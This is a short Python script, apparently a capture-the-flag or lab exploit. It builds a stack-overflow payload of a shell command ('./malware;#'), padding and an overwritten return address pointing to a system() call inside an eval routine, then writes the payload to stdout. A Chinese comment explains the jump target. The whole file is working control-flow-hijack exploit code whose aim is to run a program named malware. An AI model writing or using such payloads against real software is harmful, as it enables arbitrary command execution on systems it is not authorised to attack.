#!/usr/bin/env python3
import struct
import sys

command = b'./malware;#'
padding = b'A' * (0x18 - len(command))

# 跳转到 eval 中调用 system(command_buf) 的位置
return_addr = struct.pack('<Q', 0x401a70)

payload = command + padding + return_addr

sys.stdout.buffer.write(payload)

